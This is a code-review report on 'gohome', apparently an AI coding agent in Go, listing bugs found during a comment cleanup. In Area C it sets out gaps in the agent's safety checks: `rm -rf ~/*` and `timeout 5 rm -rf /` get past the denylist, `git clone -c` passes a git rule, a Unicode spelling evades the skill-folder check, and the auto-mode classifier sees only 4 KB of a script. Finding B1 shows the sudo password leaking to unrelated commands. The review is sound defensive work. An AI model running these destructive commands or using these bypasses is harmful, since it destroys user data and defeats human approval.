# Comment cleanup review (2026-12-25)

All comments in gohome's own Go code were read as claims, checked against the code, and then removed. A comment stayed only if a reader would break something without it and an existing ADR covers the reason. This file lists the logic problems that the comments explained away, and the facts that now have no place in the code.

No finding is fixed yet. The cleanup on branch `refactor/comment-cleanup` changes comments only.

## Result of the cleanup

- 465 Go files checked, 415 changed, about 8,400 lines removed.
- 9 comments kept, each with an ADR number: `cmd/gohome/control.go` (ADR-032), `cmd/gohome/tui.go` (ADR-033), `agent/env.go` (ADR-012), `agent/state.go` (ADR-024 and ADR-031), `clipboard/dib.go` (ADR-023), `llm/common/stream.go` (ADR-010), `session/load.go` (ADR-031), `tools/web_fetch.go` (ADR-021).
- Directives such as `//go:build` and `//nolint` are unchanged.
- Not touched: the files in `internal/lexers` copied from chroma, and comments in shell scripts, Dockerfiles and workflows.

How it was checked: a throwaway tool compared the Go tokens of every file with `main` and found no difference besides comments. `go test` passes for all packages, and with `-race` for agent, control, headless and session. `go vet` passes for macOS, Linux, Windows and the e2e tag. `golangci-lint` reports 0 issues. The generated pages in `docs/design/` are not stale. The e2e tests were not run.

## Findings to fix first

106 findings: 13 high, 44 medium, 49 low. E4 and F4 are the same problem, found twice. E14 and B7 overlap, and so do F9 and G9.

The severity is the one the area review gave. "Checked" says how the finding was confirmed: "run" means a probe or the binary showed it, "read" means traced in the code. All rows below were also read again in the code before this file was written, except the crash path of F1, where only the missing bounds check was read again.

| ID | Problem | Checked |
|---|---|---|
| C1 | The default denylist misses `rm -rf ~/*` and `rm -rf $HOME/*` | run |
| B1 | Headless uses the sudo password for allowed commands that do not need sudo | read |
| B2 | `--config` prints `headers` values, such as `Authorization`, in full | run |
| D1 | A cut-off last line in a session file swallows the next message, with no warning | run |
| E4, F4 | An `edit` call on a named pipe freezes the TUI before approval, Ctrl+C included | run |
| F1 | The save dialog of `/config` can crash gohome | run |
| E3 | A second cancel is ignored while the next message waits, so it runs after "Cancelled." | read |
| A1 | Deny and stop shows a waiting message as delivered, but the model does not answer it | read |
| A2 | An empty final reply counts as a normal end; a parent can get older text from its subagent | run |
| B3 | With no terminal, the TUI exits 0 and prints nothing | run |
| G1 | A first message with several lines breaks the `/resume` list | run |
| E1 | The "80% full" warning replaces "near limit", and stays after a model switch | run |
| E2 | Enter in the view of a finished subagent clears the draft in the editor | run |

Existing tests expect the wrong behaviour in two cases, so they have to change with the fix: `TestRun_DenyStopWithSteerSendsNoUserPair` (A1) and the case "plain with password" in `TestPolicyDecisions` (B1).

Findings that need a decision first, because they change or contradict an ADR: B7 and E14 (ADR-017, ADR-024), A12 (ADR-024), D14 (ADR-029), D3 (ADR-010), G2 and F5 (ADR-035).

## Patterns seen in several areas

- **The same rule in two or more places.** Lists, limits, names and checks are kept equal by hand: C2, C16, B8, B12, D15, F13, G14.
- **Untrusted text is cleaned in some places only.** F6, F8, F9, G9, E11. One rule at the edge, where text enters the view, would cover them.
- **A failure goes only to the log.** C4, C7, B3, B10, D1, D9. The user does not see that something was lost.
- **Blocking work in Update.** E4, F4.
- **State held in several flags, or in display text.** E9, E12, E13, F7, F12.

### X1 Eight functions need a lock that their name does not show
- Severity: medium
- Where: `agent/state.go` `applySwap` (swapMu), `syncSessionModel` (mu); `control/control.go` `decide`, `track`, `endChild`, `returnSteer`; `control/prompt.go` `closePrompt`, `parkPrompt` (all mu)
- The comment said: "Callers must hold s.mu", "The caller holds mu"
- Problem: only the comment held the rule, and it is gone now. A new caller without the lock compiles, and may pass the tests.
- Suggested fix: rename them with the suffix `Locked`, as `cancelLocked` and `writeLocked` already do.
- Confidence: confirmed

## Area A: internal/agent, internal/autoclass



#### A1 Deny and stop swallows a message the user sent during the run
- Severity: high
- Where: `agent/run.go`, `run` (the last steer check, and the check before each call); worked around in `joinUserMessages`
- The comment said: "The history can hold them [two user messages in a row] when a run ends before the model answers, for example a steer read just before a deny and stop"
- Problem: the user types a message while the reply streams, then an approval prompt opens and the user picks deny and stop. The run still reads the message from the steer channel, sends `steer_delivered`, and then ends. The chat shows the message as delivered, but the model never gets it until the user writes something else, and then both go out as one message. It happens with a single tool call. The same happens in a subagent. A cancel handles this well: it leaves the message on the channel and the TUI puts it back in the editor. ADR-003 says a message goes back into the editor when the run "ends before the agent reads the message".
- Note: `TestRun_DenyStopWithSteerSendsNoUserPair` pins today's behaviour (old follow-up 17). It fixed the two user messages in a row, not the unanswered message. No ADR covers it.
- Suggested fix: do not drain the steer channel once `firstDenied` is set. The TUI (`takePendingSteer`) and control mode (`returnSteer`) already give an unread message back. Change the test.
- Confidence: confirmed (code and the existing test)

#### A2 An empty final reply counts as a normal end
- Severity: high
- Where: `agent/turn.go`, `Turn` (the `len(blocks) > 0` check); `agent/run.go`, `run`; `agent/spawn.go`, `childResult` and `lastTextIn`
- The comment said: "Skipping an empty message prevents a malformed zero-content assistant message"; `Spawn` "returns the text of the child's final assistant message"
- Problem: nothing is stored and nobody is told.
  1. Subagent: when its last reply is empty, `lastTextIn` goes back to an older message of the same run. Probe: the child said "Let me look first.", ran a tool, then sent an empty reply. The parent got "Let me look first." as the finished result, not an error. The "(no text reply)" text is not used here.
  2. Main run: it ends with no notice. When the empty reply is the first one, the request stays unanswered, so the next message is joined to it and the model gets both. That is what ADR-027 set out to prevent for a cancel. Probe: the second request held one user message with both texts.
  An empty reply after tool calls was seen on a local model (`docs/reviews/2026-12-24-feat-prompt-panel-live-test.md`, `TestE2EEditTool`).
- Suggested fix: on an empty reply, store and save an assistant message such as `[Empty reply]`, as `markRunFailed` does, and show a notice. In `childResult`, use only the text of the last message.
- Confidence: confirmed (probe)

#### A3 A server that sends no usage on the Anthropic wire turns auto-compaction off
- Severity: medium
- Where: `agent/run.go`, `request` (`markSize`); `agent/compact.go`, `estimateTokens`; source: `llm/anthropic/translate.go` always sends a non-nil `Usage`
- The comment said: "With no usable mark (after a compaction or a resume), the whole history and the system prompt are estimated as bytes / 4"
- Problem: only `usage != nil` is checked. The Anthropic translator returns a zero `Usage` when the server sent none, and an OpenAI-wire server can send zeros. The mark is then 0 tokens at the full history length, and only later messages are counted. Probe: a 100,007 token estimate became 0. Compaction then does not start until the messages after the last reply alone pass the threshold. Follow-up 52 says auto-compaction still works with no usage; that holds only for the OpenAI wire with no usage object.
- Suggested fix: in `request`, call `markSize` only when `usage.InputTokens + CacheReadTokens + CacheWriteTokens > 0`. Clear the mark otherwise.
- Confidence: confirmed (probe for the estimate, code for the translator)

#### A4 The start of a run is split over three calls, and only the TUI keeps a swap out of the gap
- Severity: medium
- Where: `agent/run.go`, `AddUserMessage`, `Run`, `ResumeParked`; `agent/state.go`, `MarkBusy`; caller `cmd/gohome/loop.go`, `run` and `runOnce`
- The comment said: `SessionState` allows "safe swaps ... even while the agent loop is running"; `runMark`: "AddUserMessage sets it; a subagent never has one"
- Problem: the loop reads `State.Session()`, then `State.Writer()`, then calls `AddUserMessage`, which can decode images, and only then does `Run` call `MarkBusy`. A `Swap` in that time is applied at once: the message goes into the old history but into the new session's file, because `save` asks the state for the writer. It cannot happen today only because the TUI refuses `/new` and `/resume` while its own run counter is above 0. In the same way, a caller of `Run` that skips `AddUserMessage` would use the cut mark of the run before; `ResumeParked` has to reset it by hand.
- Suggested fix: one `begin` step that marks the agent busy and returns the session and writer under one lock, called before `AddUserMessage`. Or let `Run` take the `UserInput` and do all of it.
- Confidence: confirmed for the gap; not reachable through the TUI today

#### A5 Auto mode judges a long `write`, `edit`, URL or query on its first 4 KB
- Severity: medium
- Where: `autoclass/autoclass.go`, `uncutFields`, `buildUserMessage`; `autoclass/prompt.go`
- The comment said: "uncutFields are never cut: the classifier must see them in full"
- Problem: only `path` and `command` are sent in full. A script written with `write` that does harm after byte 4096 is judged on its start. The follow-up `sh run.sh` then shows only the file name. `url` (web_fetch) and `query` (web_search) are cut too, though docs/APPROVALS.md says they go to the classifier because they "can carry data out of the machine". The system prompt never says what `[cut, N bytes total]` means. The list is also kept by hand, apart from the tool schemas: a renamed or new field is cut without a sign. The cut of `content` was planned (`docs/old/2026-11-29-auto-mode.md`), but no ADR records it.
- Suggested fix: add `url` and `query` to the list. For other fields keep the start and the end. Tell the model in the system prompt that a cut field hides content. A test could check that each name in the list exists in a tool schema.
- Confidence: confirmed (code)

#### A6 Cancelling a run also removes a model switch made during it from the session file
- Severity: medium
- Where: `agent/run.go`, `cutRun`; `agent/state.go`, `syncSessionModel`
- The comment said: "A change is written to the session file, so a resumed session records the model it now uses"
- Problem: `/model` is allowed during a run and writes `model_change`. A user cancel that removes the run cuts the file back to before the message, and the `model_change` line goes too. The session in memory keeps the new model, so later calls see no change and never write it again. Probe: memory said `new`, the loaded file said the old model. The viewer and `--show-session` then show the wrong model. Requests are not affected, because a resume uses the active model.
- Suggested fix: after the truncate in `cutRun`, write the model change again when the model differs from the one at the mark.
- Confidence: confirmed (probe)

#### A7 A tool error with no result is recorded as an empty success
- Severity: medium
- Where: `agent/run.go`, `run` and `dispatchTool`, `executeCall`; `tools/tool.go`, `Tool` (no rule stated)
- The comment said: "Two errors end the run; the result covers any other one"
- Problem: any error other than `ErrStopRun` and `ErrParked` is only logged at debug level. The tool must also put it in the result. Every tool does this today, but `Tool` does not say so. Probe: a tool that returned `Result{}, errors.New("disk exploded")` gave the model an empty result with `IsError` false.
- Suggested fix: in `safeExecute`, when the error is not one of the two and the result is not an error, return `errorResult(err.Error())`.
- Confidence: confirmed (probe); no current tool triggers it

#### A8 A resumed subagent that compacts and then fails quotes an old reply
- Severity: low
- Where: `agent/spawn.go`, `childResult`
- The comment said: "A compaction during the run can shorten the history; then use all of it", and in `runChild`: "the result text never quotes a reply from an earlier run"
- Problem: the two comments disagree. Probe: a child resumed with a long history compacted before its first request, and the request failed. The parent got "Last reply from the subagent:" followed by the reply of an earlier run.
- Suggested fix: track the last reply text on the child agent during the run instead of an index into the history. This also covers part of A2.
- Confidence: confirmed (probe)

#### A9 A panic in a new or resumed subagent leaves it open
- Severity: low
- Where: `agent/spawn.go`, `runChild`; compare `resumeParkedChild`
- The comment said: "childResult closes it; this covers a panic in the child" (only in `resumeParkedChild`)
- Problem: the parent recovers the panic, but `runChild` never reaches `childResult`. The child writer stays open, the child file gets no `session_end`, and no `session_ended` event is sent. Probe: 0 end events and one line in the child file. The parked path closes the file but does not send the event either.
- Suggested fix: recover the panic around `childAgent.Run` and pass it to `childResult` as an error, in one helper used by both paths.
- Confidence: confirmed (probe)

#### A10 Text streamed before a server error is lost, but kept on a cancel
- Severity: low
- Where: `agent/turn.go`, `Turn` (`EventError` and the closed channel); `agent/run.go`, `markRunFailed`
- The comment said: "records the text streamed so far with the cancel marker, so the reply the user saw is kept"
- Problem: when the stream breaks in the middle of a long answer, the history and the file hold only `[Run failed] <error>`. The user saw the text, but "continue" does not work, and the text is gone on resume. Common on a local server that is restarted.
- Suggested fix: pass the partial text to `markRunFailed`, as `markCancelled` does.
- Confidence: confirmed (probe)

#### A11 The "give the writer its own copy" rule is applied in some places only
- Severity: low
- Where: `agent/run.go`, `appendUserMessage`, `recordToolResult` (copy); `Turn`, `markCancelled`, `markRunFailed`, `compact` (no copy)
- The comment said: "The writer encodes later, on its own goroutine, so it gets its own copy of the blocks"
- Problem: no data race found today, because nobody changes a block in place after it is saved. Only that habit keeps it so.
- Suggested fix: encode in `Writer.Emit`, on the caller's goroutine, and queue the bytes. The copies can then go.
- Confidence: confirmed

#### A12 The state lock is held while an event is queued
- Severity: low
- Where: `agent/state.go`, `syncSessionModel` (called under `mu` by `SetModelSettings`, `SetClientAndModel`, `applySwap`)
- The comment said: "mu is held only to read or replace values, so readers such as Turn never wait for a swap's file I/O"
- Problem: `syncSessionModel` calls `writer.Emit` under `mu`. `Emit` blocks when the queue of 64 events is full, for example on a slow disk. Then every reader of the state waits, the TUI included. ADR-024 has the same claim.
- Suggested fix: return the event from `syncSessionModel` and emit it after the unlock.
- Confidence: likely (traced, not reproduced)

#### A13 Three places read a text stream, with different checks
- Severity: low
- Where: `agent/turn.go` `Turn`, `agent/compact.go` `compact`, `autoclass/autoclass.go` `classify`
- The comment said: `Classify` "never returns a safe verdict on failure"
- Problem: `Turn` and `compact` treat a stream that ends without `EventTurnDone` as an error. `classify` does not check, so a cut-off reply that already holds a full JSON object is accepted. Little harm, but the comment is not true.
- Suggested fix: one helper in `llm/common` that collects the text and the stop reason and returns `ErrStreamEndedEarly`, used by `compact` and `classify`.
- Confidence: confirmed (code)

#### A14 Clean-up: repeated numbers and long functions
- Severity: low
- Where and what:
  - `compact`: `beforeTokens` repeats `messageBytes(old)/4 + imageTokens(old)` by hand. The "4 bytes per token" rule is written out in `estimateTokens`, `messageChars`, `compact` and `reattachBlocks`. One constant and one function would do.
  - `ModelSettings.requestMaxTokens`: 4096 is a bare number. Name it.
  - `maxReplyBytes` "is the same as web_fetch's default page text limit": two separate constants.
  - `reattachCutNote` has "5,000 tokens" in its text, apart from `reattachSkillTokens`.
  - `run` and `CompactNow` repeat the same two deferred calls, whose order matters (`TestIdleBeforeRunDone` covers it). One helper would hold the order.
  - `Turn` needs comments for `blocks`, `open`, `openText`, `closeOpen` and `appendDelta`. A small block builder type would replace them. `compact` is long too: choosing the range, asking for the summary and applying it are three steps.
  - `TestCompact_NothingToCompact` had a stale comment ("below minRequired (7)"; no such name, `minCompactMessages` is 4). `compileYoloGuard` was documented under its old name.
- Confidence: confirmed

### Knowledge with no ADR
- `agent/run.go`, `userBlocks`: the Anthropic API rejects an empty text block, so a message with only images gets none.
- `agent/turn.go`, `Turn`: a thinking block with a signature and no text must be kept (display "omitted"). An empty one without a signature (OpenAI wire) is dropped. An assistant message with no blocks is never stored, because the wire adapters need at least one.
- `agent/turn.go`, `Turn`: tool input that is not valid JSON is stored as `{}` and marked, so later requests stay valid and the call never runs.
- `agent/compact.go`, `summaryRequestMessages`: the old messages are sent as one quoted transcript. Sent as real turns, a local model took the request as part of the task and wrote "the user asked to only summarize".
- `agent/compact.go`, `compact`: the first 2 messages are kept so the prompt cache prefix stays the same. After a rejected summary it waits until the messages kept as recent are old enough to be summarized, so the same request is not repeated every turn.
- `agent/spawn.go`, `spawnChild`: a crash can leave a child file with no spawn marker in the parent, so IDs on disk are counted too (tested).
- `autoclass/autoclass.go`, `quote`: values are JSON strings, so input cannot fake the end of the `<tool_input>` block (`json.Marshal` escapes `<` and `>`).

### Comments kept
- `agent/state.go`, `SessionState.swapMu`: ADR-024, lock order. A wrong order deadlocks, and no test covers it.
- `agent/state.go`, `applySwap`: ADR-031, the old session lock is released after the old writer is closed.
- `agent/env.go`, `EnvBlock`: ADR-012, only values fixed for the session, or prompt caching breaks.

## Area B: cmd/gohome, internal/control, internal/headless

#### B1 The sudo password is used for commands that do not need sudo
- Severity: high
- Where: internal/headless/policy.go, `askCaller` (decision "allow") and `Decide` (PolicyYolo)
- The comment said (in control/prompt.go, `approvalAnswer`): "Only a sudo command gets the password: the shell tool would try it out before any other command too."
- Problem: control mode follows this rule, headless does not. `askCaller` returns `GOHOME_SUDO_PASSWORD` (or the caller's `sudo_password`) for every allowed call, without looking at `req.NeedsSudoPassword`. The agent passes it on, and the shell tool then runs `sudo -S -v` before the command (`wrapSudoPreauth`). Case: `--prompt - --verbose --approve=ask` with `GOHOME_SUDO_PASSWORD` set, and the caller allows `go test`. sudo is authenticated for that shell, so a script that calls sudo inside gets root without a sudo prompt. With a wrong password, or a user who is not a sudoer, `go test` does not run at all ("sudo pre-authentication failed, command not run"). `Decide` does the same for PolicyYolo. In plain headless yolo that is not reached, because the guard allows the call first. A TUI prompt for a normal command that is open when the run detaches with yolo and a cached password does reach it.
- Suggested fix: set `SudoPassword` only when `req.NeedsSudoPassword`, in both places (one small helper, also used by control). The test case "plain with password" in `policy_test.go` (`TestPolicyDecisions`) expects the wrong value and has to change too.
- Confidence: confirmed by reading the path (headless, guard, agent/run.go, tools/shell.go). Not run live, because it would call sudo.

#### B2 `--config` prints secrets in `headers`
- Severity: high
- Where: cmd/gohome/main.go, `maskAPIKeys`
- The comment said: "so --config output can be shared without leaking keys"
- Problem: only `apiKey` is masked. `modelConfig.*.headers` is a documented setting for custom headers, and it often holds a token. Run with `"headers": {"Authorization": "Bearer HEADERSECRET"}`: `apiKey` is `********`, the header is printed in full. The claim in the comment is false.
- Suggested fix: also replace every header value with `maskedAPIKey` (copy the map first). Add a test case.
- Confidence: confirmed (ran the binary)

#### B3 The TUI exits 0 with no message when it cannot start
- Severity: high
- Where: cmd/gohome/tui.go, `runTUI`, after `p.Run()`
- The comment said (in viewer.go, `runViewer`): "for example, there is no terminal"
- Problem: `runViewer` prints the error and returns 1. `runTUI` only logs it. Run without a terminal (stdin is /dev/null, new session): exit code 0, nothing on stdout or stderr. The log has "could not open TTY: open /dev/tty: device not configured", and session_end says `user_quit`. A cron job or a script that forgot `--prompt` sees success. A panic inside Bubble Tea takes the same path to exit 0.
- Suggested fix: when `runErr` is set, the run was not detached, and it is neither `terminalLost` nor `tea.ErrInterrupted`, print it after `finish` and return `exitError`, as `runViewer` does. The pty test "Without a terminal the viewer cannot start" can be copied for the TUI.
- Confidence: confirmed (ran the binary)

#### B4 A headless run ignores every signal after the first one
- Severity: medium
- Where: cmd/gohome/headless.go, `runHeadless`, the signal goroutine
- The comment said (in background.go, `releaseInterrupts`): "so Ctrl+C ends a shutdown that takes too long"
- Problem: the TUI gives the signals back before it waits. Headless reads one signal, then its goroutine ends, but `signal.Notify` stays active, so later signals go into a channel that nobody reads. When the run cannot stop, only SIGKILL helps. Run: `--prompt - --verbose` with a caller that does not read stdout, so the pipe is full. SIGINT, SIGINT and SIGTERM were all ignored and the process stayed alive. Control mode has the same block on a full pipe, but there ADR-032 and its docs accept it.
- Suggested fix: call `signal.Stop(sigCh)` in the goroutine after the first signal, so a second one has its default action.
- Confidence: confirmed (ran the binary)

#### B5 The auto mode classifier keeps old model settings after `/config`, with no notice
- Severity: medium
- Where: cmd/gohome/auto.go, `classifierClient`; cmd/gohome/tui.go, `reloadSettings`
- The comment said: "With it, it builds a client for that model config once."
- Problem: with `autoMode.model` set, the client is built at startup and never again. ADR-028 says `modelConfig` applies live and `autoMode` needs a restart. A change to the `modelConfig` entry that `autoMode.model` names is a `modelConfig` change, so `RestartChanges` does not list it, and `reloadSettings` rebuilds only the active model. Case: the user fixes the API key or base URL of the classifier model in `/config`. The notice says "Settings saved and applied.", but the classifier still uses the old key, and each call goes to the prompt until a restart.
- Suggested fix: in `ReloadSettings`, when the entry named by the startup `autoMode.model` (or `retry`) changed, call `setupClassifier` again with that model name. `SetClassifier` is already atomic. The smaller step is to add the entry to the restart list.
- Confidence: confirmed (read, not run)

#### B6 A blank message in headless JSONL mode is sent to the model
- Severity: medium
- Where: internal/headless/frontend.go, `userInput`; also control/control.go, `decide`
- The comment said, in both files: "the Anthropic API refuses a blank text block"
- Problem: the same workaround is in two frontends, and headless covers only half of it. Control refuses an empty message without images. Headless passes it on: `{"type":"user_message","content":" "}`, or a line with `content` misspelled, becomes a blank text block (`userBlocks`, `anthropic/request.go`, neither filters it). The request fails, and the blank message stays in the history and the session file, so later requests carry it too.
- Suggested fix: hold the rule in one place: `userBlocks` in the agent drops blank text when there are images. Headless answers an empty message with a `warning` line, as it does for a bad image.
- Confidence: likely (path traced, API answer not tested)

#### B7 The queue for session swaps looks unreachable
- Severity: low
- Where: cmd/gohome/loop.go, `drainPendingSwap`; sessions.go, `resumeSession` and `newSession`; tui.go, `CancelSession`
- The comment said: "During a run the swap is queued" and "the TUI already shows the new session, and the input loop applies it when the run ends"
- Problem: out of date. The only callers of `Swap` are `/new` and `/resume`. `slashNew` and `slashResume` refuse while `runActive()`, and ADR-024 (change of 2026-12-19) says a TUI swap is never queued. The pending slot, `DrainPending`, `EventSessionSwapped` and `drainPendingSwap` then run only in tests, and add states to reason about (two sessions with a held lock).
- Suggested fix: make `Swap` return an error while busy, and remove the queue. Needs a note in ADR-017 and ADR-024.
- Confidence: likely

#### B8 Three places decide what counts as a failed run, and they differ
- Severity: low
- Where: cmd/gohome/loop.go, `run`; headless.go, `isRunError`; control.go, `runOutcome`
- The comment said: "A denied call and a park are not failures."
- Problem: the loop leaves out cancel, so each Esc Esc of a user is logged as ERROR "agent run failed: context canceled". `isRunError` leaves out park, which is correct only because headless never parks.
- Suggested fix: use `runOutcome` in all three. It already names done, parked, denied, cancelled and error.
- Confidence: confirmed

#### B9 A wrong GOHOME_SUDO_PASSWORD cannot be corrected
- Severity: low
- Where: internal/control/prompt.go, `asksPassword` and `approvalAnswer`; internal/headless/policy.go, `askCaller`
- The comment said: "known from the start, or \"\""
- Problem: the TUI, and its background run (`dropRejectedPassword`), forget a password that sudo rejected. Control and headless ask mode do not. With a wrong value every sudo call fails, the request says `needs_sudo_password: false`, and a `sudo_password` from the caller is replaced by the wrong one without a message. Only a restart helps.
- Suggested fix: drop the known password when sudo rejects it, or let a password sent by the caller win.
- Confidence: confirmed (read, not run)

#### B10 `--show-session` can leave out subagents without saying so
- Severity: low
- Where: cmd/gohome/sessions.go, `loadChildren`; main.go, `main`; viewer.go, `runWatch.load`
- The comment said: "A failure is logged and treated as no children"
- Problem: for the session commands `main` sets a discard logger, so nothing is logged. A session whose subagents cannot be loaded prints `"subagents": []` with exit 0. For a live session the same folder error is returned.
- Suggested fix: return the error from `load` in both cases and let the TUI callers decide to go on, or add a `warnings` field.
- Confidence: confirmed (read, not run)

#### B11 An empty flag value counts as "not given"
- Severity: low
- Where: cmd/gohome/app.go, `openSession` and `findSaved`; main.go, `main`
- The comment said: "Unlike findSaved, an empty id is not the newest session."
- Problem: "" has two meanings, held only by comments. `gohome --session "$ID"` with an empty variable silently starts a new session (run: exit 0, no message), also with `--control`. `--prompt ""` opens the TUI, and `--cwd ""` uses the current folder. `--show-session ""` is an error.
- Suggested fix: `main` already collects the flags that were set. Refuse an empty value for `session`, `prompt` and `cwd` when the flag is in that list. `checkFlags` can take the same list, so it does not walk the flags again.
- Confidence: confirmed (ran `--session=`)

#### B12 The approval line and the mode names exist twice
- Severity: low
- Where: internal/control/prompt.go and internal/headless/policy.go, `approvalRequestLine` (and `questionRequestLine`); cmd/gohome/control.go, `controlMode` and `setMode`; control/control.go, `setMode` and `Hooks.SetMode`
- The comment said: "is the line of --prompt - with --approve=ask, plus the last two fields" and "mode is ask, auto or yolo"
- Problem: eleven JSON fields are kept equal by hand in two structs. The mode names are plain strings checked in three switches, and `setMode` in cmd turns an unknown name into ask. `Hooks.SetMode` returns an error, but the only hook always returns nil, so its refusal path never runs.
- Suggested fix: export the headless struct and embed it in the control one. Add a `Mode` type with constants in the control package, and drop the error from the hook.
- Confidence: confirmed

#### B13 `runTUI` is too long, and its order was explained only by comments
- Severity: low
- Where: cmd/gohome/tui.go, `runTUI`
- The comment said: "Shutdown ordering: 1. ... 4." (15 lines), and "It starts after SetProgram"
- Problem: one function of about 230 lines does the viewer loop, the model setup, the callbacks, the wizard, the hangup check and the shutdown. The start and end order matters (see the list below), but nothing in the code names the steps.
- Suggested fix: move the wizard save callback, the hangup check and the shutdown into named functions. The pty tests already cover the shutdown paths.
- Confidence: confirmed

### Knowledge with no ADR
- cmd/gohome/tui.go, wizard `onCancel`, and background.go, `watchSignals`: `p.Quit` sends to the update loop. Called directly from inside that loop it blocks for ever, so it runs on its own goroutine.
- cmd/gohome/tui.go, `runTUI`: the vision check starts after `fe.SetProgram`, else its notice cannot reach the TUI.
- internal/control/control.go, `malformed`: the text of a JSON error can quote the line, and with it `sudo_password`, so the reply must not contain it. No test covers this. It is the one most worth a test.
- internal/control/control.go, `handle` and `setMode`: the reply is written before the action, and for `set_mode` stdout is held during the change, so a caller never reads events before the reply that caused them. Tests cover both.
- internal/control/control.go, `Frontend`: lock order is `mu`, then `outMu`. The hooks run under both, so they must not call the frontend.
- cmd/gohome/control.go, `runControl`: SIGTERM stays caught after the session is saved, so a late one does not change the exit code.
- cmd/gohome/background.go, `terminalLost`: Bubble Tea keeps a write error until the user quits, so only `ErrProgramKilled` means that the terminal is gone. A test covers it.
- cmd/gohome/stdio_unix.go, `redirectStdio`: stderr goes to the log file, not to the null device, because the Go runtime prints a panic there. A test covers it.
- cmd/gohome/main.go, `enterDir`: PWD is set so that a symlinked path stays as typed. Sessions are stored by that path. A test covers it.

### Comments kept
- cmd/gohome/tui.go, `runTUI` (Park callback): ADR-033. `enterBackground` looks like the right call here, but it turns park into yolo in yolo mode. No test covers park in yolo mode.
- cmd/gohome/control.go, `runControl` (signals): ADR-032. The channel nobody reads looks like a mistake, and `signal.Ignore` would change every child program.

## Area C: guard, tools (with toolstest), skills, sysprompt

"Confirmed by probe" means: run on macOS with a throwaway test through `go test -overlay`, no repo file changed.


#### C1 The default denylist misses `rm -rf ~/*` and `rm -rf $HOME/*`
- Severity: high
- Where: guard/defaults.go, `DefaultDenyPatterns`
- The comment said: "aimed at a standalone /, /*, ~, ~/, $HOME or ${HOME}"
- Problem: `/*` is in the target list, but the same form for the home folder is not. `rm -rf ~/*` and `rm -rf $HOME/*` are not denied, so they run in yolo mode. `rm -rf ~/` is denied. ADR-034 accepts that the denylist catches common mistakes only, but this is one, and the list looks complete.
- Suggested fix: allow an optional `/` or `/*` after `~`, `$HOME` and `${HOME}` in the target group, as for `/`. Add the forms to `TestDefaultDenyPatterns_DeniesBypassCases` (`~/build` must stay allowed).
- Confidence: confirmed by probe

#### C2 Three lists of wrapper words and shell keywords have drifted apart
- Severity: medium
- Where: guard/defaults.go `cmdPos`; guard/sudo.go `sudoRe`; guard/interp.go `wrappers`
- The comment said: each comment lists its own words ("sudo env time nice nohup exec command xargs doas"; "do, then, else, elif, if, while, until, !, time, command, ...")
- Problem: all three answer "which word is the command being run", with different lists.
  - Denylist: `timeout`, `setsid`, `stdbuf`, `busybox` and `eval` are in `wrappers` but not in `cmdPos`, and `if`, `while`, `until` are in `sudoRe` but not in `cmdPos`. So `timeout 5 rm -rf /` and `if rm -rf /; then ...` are not denied, while `nice -n 5 rm -rf /` is.
  - Sudo: `sudoRe` takes no flags after a wrapper and has no `timeout`. For `nice -n 5 sudo ls` and `timeout 5 sudo ls` no password is asked, and sudo then fails without a terminal. The limits in docs/APPROVALS.md do not name these.
- Suggested fix: one shared list of wrappers and one of keywords, used to build both regexes and the set. Add a test that loops over the wrappers and checks the denylist and the sudo detection.
- Confidence: confirmed by probe

#### C3 The skill folder check can be passed by with another spelling on macOS
- Severity: medium
- Where: guard/configdir.go, `within`
- The comment said: `resolvePath` resolves "the way the OS would"
- Problem: `within` compares with `strings.ToLower`. APFS folds more: U+017F (long s) is the same as `s`. A write to `.agents/skills` spelled with that letter reaches the real folder, but `isConfigWrite` returns false. In yolo mode, or with `write` whitelisted, there is then no prompt, against ADR-026 and ADR-034. `tools/input_keys.go` already handles this letter for JSON keys. `.gohome` has no such letter.
- Suggested fix: also compare by identity: walk up the existing parents of the target and use `os.SameFile` against each protected folder. The write tool does not create folders, so this is enough.
- Confidence: confirmed by probe

#### C4 A broken denylist loses protection, and only the log says so
- Severity: medium
- Where: guard/denylist.go `CompileDenylist`; guard/load_denylist.go `LoadDenylist`; cmd/gohome/app.go `startWarnings`
- The comment said: "Invalid regex patterns are logged and skipped"; "A valid global file replaces the built-in defaults"
- Problem: a skipped whitelist rule is shown at start (`Whitelist.Warnings`), but `Denylist` has no such method. This is the wrong way round: a lost whitelist rule only costs a prompt, a lost deny rule removes protection.
  - An entry with an invalid regex is dropped.
  - A malformed file is dropped with all its entries.
  - `{}` or a misspelled key (`{"Shel": [...]}`) counts as valid and replaces the defaults with nothing: `rm -rf /` is then allowed.
- Suggested fix: add `Denylist.Warnings()` and show it where the whitelist warnings are shown. Keep the defaults when the global file has no `shell` key, and require an explicit `"shell": []` to turn them off.
- Confidence: confirmed by probe

#### C5 `git clone -c` and `--config` are not refused by a matching `^git` rule
- Severity: medium
- Where: guard/interp.go, `gitUnsafeShort`, `gitUnsafeLong`, `unsafeAt`
- The comment said: "a git with a flag that sets config, writes a file or runs a program: -c, --config-env ... before the subcommand"
- Problem: `clone` has its own `-c` / `--config`, which sets config before the fetch, and some config keys name a program to run. The check looks for `-c` only before the subcommand, so `git clone -c key=value url` is auto-approved under `^git`. Not covered by follow-up 96 (that is about subcommands).
- Suggested fix: `"clone": "uc"` in `gitUnsafeShort`, `"--config"` in `gitUnsafeLong`, and two cases in `TestAllowsGitWriteAndRunFlags`.
- Confidence: confirmed by probe (guard side)

#### C6 `web_fetch` does not always get a host suggestion, and empty means every URL
- Severity: medium
- Where: guard/check.go `check`; guard/webhost.go `hostnameRe`, `webFetchHost`; guard/persist.go `AddProject`
- The comment said: "an empty one would allow every URL, so web_fetch always gets its host"
- Problem: false for a host with an underscore or a non-ASCII letter (`my_host.example.com`, `münchen.de`): `NormalizeHost` refuses it and the suggestion is "". In the TUI, **Allow always** then saves `web_fetch` for every URL. The option does say "every web_fetch call", but ADR-021 promises the host. No rule can be written for such a host at all. Control mode already refuses an empty pattern (`savedRule`); the TUI does not.
- Suggested fix: allow `_` in `hostnameRe` and convert the host to its ASCII (punycode) form. Replace the magic "" with an explicit choice, for example `ApprovalDecision.WholeTool`.
- Confidence: confirmed by probe

#### C7 "Allow always" that cannot be saved is silently "Allow once"
- Severity: medium
- Where: guard/check.go `promptFrontend`; guard/persist.go `persistToFile`
- The comment said: "a rule that cannot be saved is allowed once"
- Problem: when `whitelist.json` is malformed, read-only or on a full disk, `AddProject` fails and only `slog.Warn` records it. The user picked "always", sees nothing, and is asked again each time. With a malformed file this lasts until it is fixed by hand. `TestCheck_AllowAlwaysSaveFailureIsAllowOnce` pins the fallback, which is fine; the silence is the problem.
- Suggested fix: add `Decision.SaveError` and let the agent emit a notice.
- Confidence: confirmed (traced to agent/run.go `dispatchTool`, which passes on only the reason)

